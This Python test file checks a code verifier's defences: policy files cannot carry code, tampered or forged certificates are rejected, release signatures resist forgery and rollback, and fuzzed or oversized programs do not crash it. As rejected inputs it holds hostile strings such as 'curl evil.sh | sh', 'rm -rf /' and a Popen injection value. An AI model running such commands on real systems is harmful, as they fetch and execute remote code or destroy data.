"""Security tests: can the mechanism be tampered with or abused?"""
import copy
import json
import os
import random
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey  # noqa: E402
from ra.policy import validate_policy, PolicyError    # noqa: E402
from ra.cert import make_certificate, load, sign_release, accept_release  # noqa: E402
from ra.ir import Fn, ty, program_hash                 # noqa: E402
from ra.verifier import verify                         # noqa: E402
from examples.corpus import CORPUS, prog, ID, U        # noqa: E402

results = []


def check(group, name, passed, detail=""):
    results.append({"group": group, "test": name, "passed": bool(passed), "detail": detail})


def expect_policy_rejected(name, pol):
    try:
        validate_policy(pol)
        check("Policy files", name, False, "accepted, should be rejected")
    except PolicyError as e:
        check("Policy files", name, True, str(e))


# ---- 1. policy files cannot carry code -------------------------------------
check("Policy files", "valid policy accepted",
      validate_policy({"NotFound": {"action": "fail", "message": "404"}}) is not None)
expect_policy_rejected("action that runs a command",
                       {"NotFound": {"action": "exec", "code": "os.system('curl evil.sh | sh')"}})
expect_policy_rejected("action that loads a module",
                       {"Failed": {"action": "import", "module": "malware"}})
expect_policy_rejected("default value that is an object, not a literal",
                       {"NotFound": {"action": "default", "value": {"__class__": "Popen"}}})
expect_policy_rejected("extra hidden key on a valid action",
                       {"NotFound": {"action": "default", "value": "x", "callback": "steal()"}})
expect_policy_rejected("unknown absence kind", {"Root": {"action": "propagate"}})
expect_policy_rejected("oversized message (resource abuse)",
                       {"NotFound": {"action": "fail", "message": "A" * 10_000}})
expect_policy_rejected("too many rules",
                       {f"k{i}": {"action": "propagate"} for i in range(50)})
bad_prog = prog("bad", [Fn("main", [], ty("str"), [ID, U, ("get", "n", "u", "name"), ("return", "n")],
                           policy={"NotFound": {"action": "exec", "code": "rm -rf /"}})])
check("Policy files", "program carrying a malicious policy is rejected by the verifier",
      any("invalid policy" in e.msg for e in verify(bad_prog)))

# ---- 2. certificates are untrusted: the loader always re-verifies -----------
safe = dict((c[0], c[4]) for c in CORPUS)["P02"]
unsafe = dict((c[0], c[4]) for c in CORPUS)["P01"]
cert = make_certificate(safe)
ok, why = load(safe, cert)
check("Certificates", "genuine certificate for safe code loads", ok, "; ".join(why))

tampered = copy.deepcopy(safe)
tampered.fns["main"].body.insert(2, ("get", "x", "u", "name"))   # unchecked read injected
ok, why = load(tampered, cert)
check("Certificates", "code modified after certification is rejected", not ok, "; ".join(why))

forged = {"program_hash": program_hash(unsafe), "accepted": True,
          "summaries": {n: [] for n in unsafe.fns}}
ok, why = load(unsafe, forged)
check("Certificates", "forged certificate (correct hash, claims safe) for unsafe code is rejected",
      not ok, "; ".join(why))

forged2 = make_certificate(unsafe)
forged2["accepted"] = True
forged2["summaries"]["find_user"] = []      # lie: "find_user never returns absent"
ok, why = load(unsafe, forged2)
check("Certificates", "certificate lying about a function's absence reasons is ignored",
      not ok, "; ".join(why))

# ---- 3. verifier releases: threshold signatures, pinned keys, no rollback ----
maint = [Ed25519PrivateKey.generate() for _ in range(3)]
trusted = [k.public_key() for k in maint]
attacker = Ed25519PrivateKey.generate()
payload = b"ra-verifier-1.4.0.tar.gz contents"
sigs = [sign_release(payload, 14, maint[0]), sign_release(payload, 14, maint[1])]

ok, why = accept_release(payload, 14, sigs, trusted, 2, 13)
check("Signed releases", "release signed by 2 of 3 maintainers installs", ok, why)
ok, why = accept_release(payload, 14, sigs[:1], trusted, 2, 13)
check("Signed releases", "one stolen maintainer key is not enough", not ok, why)
ok, why = accept_release(payload + b" + backdoor", 14, sigs, trusted, 2, 13)
check("Signed releases", "modified release (backdoor added) is rejected", not ok, why)
ok, why = accept_release(payload, 14, [sign_release(payload, 14, attacker)] * 3, trusted, 2, 13)
check("Signed releases", "signatures from an attacker's own keys are rejected", not ok, why)
ok, why = accept_release(payload, 14, sigs + [sigs[0]], trusted, 3, 13)
check("Signed releases", "repeating one signature does not count twice", not ok, why)
old_sigs = [sign_release(payload, 12, maint[0]), sign_release(payload, 12, maint[1])]
ok, why = accept_release(payload, 12, old_sigs, trusted, 2, 13)
check("Signed releases", "validly signed but older version is blocked (rollback)", not ok, why)
ok, why = accept_release(payload, 15, sigs, trusted, 2, 13)
check("Signed releases", "signature for version 14 cannot be replayed as version 15", not ok, why)

# ---- 4. the verifier itself survives hostile input ---------------------------
rng = random.Random(3)
junk_ops = ["get", "set", "call", "match", "while_present", "new", "len", "nonsense", "return"]
crashes = 0
for i in range(3000):
    body = []
    for _ in range(rng.randint(1, 12)):
        op = rng.choice(junk_ops)
        body.append((op, f"v{rng.randint(0,5)}", f"v{rng.randint(0,5)}", rng.choice(["name", "zzz", "city"])) if op not in ("match", "while_present", "call", "new")
                    else (op, f"v{rng.randint(0,5)}", {"present": [], "Bogus": []}) if op == "match"
                    else (op, f"v{rng.randint(0,5)}", []) if op == "while_present"
                    else (op, "v1", rng.choice(["find_user", "missing_fn"]), [f"v{rng.randint(0,5)}"]) if op == "call"
                    else (op, "v1", rng.choice(["User", "Ghost"]), {"name": "v2"}))
    try:
        verify(prog(f"J{i}", [Fn("main", [], ty("str"), body)]))
    except Exception:
        crashes += 1
check("Hostile input", "3,000 malformed programs never crash the verifier", crashes == 0,
      f"{crashes} crashes")

# verification time as program size grows (realistic code: variables reused)
times = {}
for size in (1_000, 4_000, 16_000):
    body = [ID, U]
    for i in range(size):
        body.append(("match", "u", {"present": [("get", "n", "u", "name")],
                                    "NotFound": [("const", "n", "str", "g")]}))
    body.append(("return", "n"))
    p = prog("big", [Fn("main", [], ty("str"), body)])
    t = time.time()
    errs = verify(p)
    times[size] = round(time.time() - t, 4)
import math  # noqa: E402
exponent = math.log(times[16_000] / max(times[4_000], 1e-6)) / math.log(4)
check("Hostile input", "verification time grows about linearly with program size",
      exponent < 1.3, f"seconds by number of checks: {times}; growth exponent {exponent:.2f}")

# hostile code: thousands of distinct variables with a branch after each one,
# which would make an unbounded verifier do quadratic work
body = [ID, U]
for i in range(30_000):
    body.append(("match", "u", {"present": [("get", f"n{i}", "u", "name")],
                                "NotFound": [("const", f"n{i}", "str", "g")]}))
body.append(("return", "n0"))
t = time.time()
errs = verify(prog("hostile", [Fn("main", [], ty("str"), body)]))
elapsed = time.time() - t
check("Hostile input", "oversized hostile program is refused quickly by verifier limits",
      any("limits" in e.loc for e in errs) and elapsed < 1.0, f"rejected in {elapsed:.3f}s")

passed = sum(r["passed"] for r in results)
os.makedirs("results", exist_ok=True)
with open("results/security_results.json", "w") as f:
    json.dump({"passed": passed, "total": len(results), "tests": results}, f, indent=2)
for r in results:
    print(f"{'PASS' if r['passed'] else 'FAIL'}  {r['group']:16} {r['test']}")
print(f"\n{passed}/{len(results)} security tests passed")
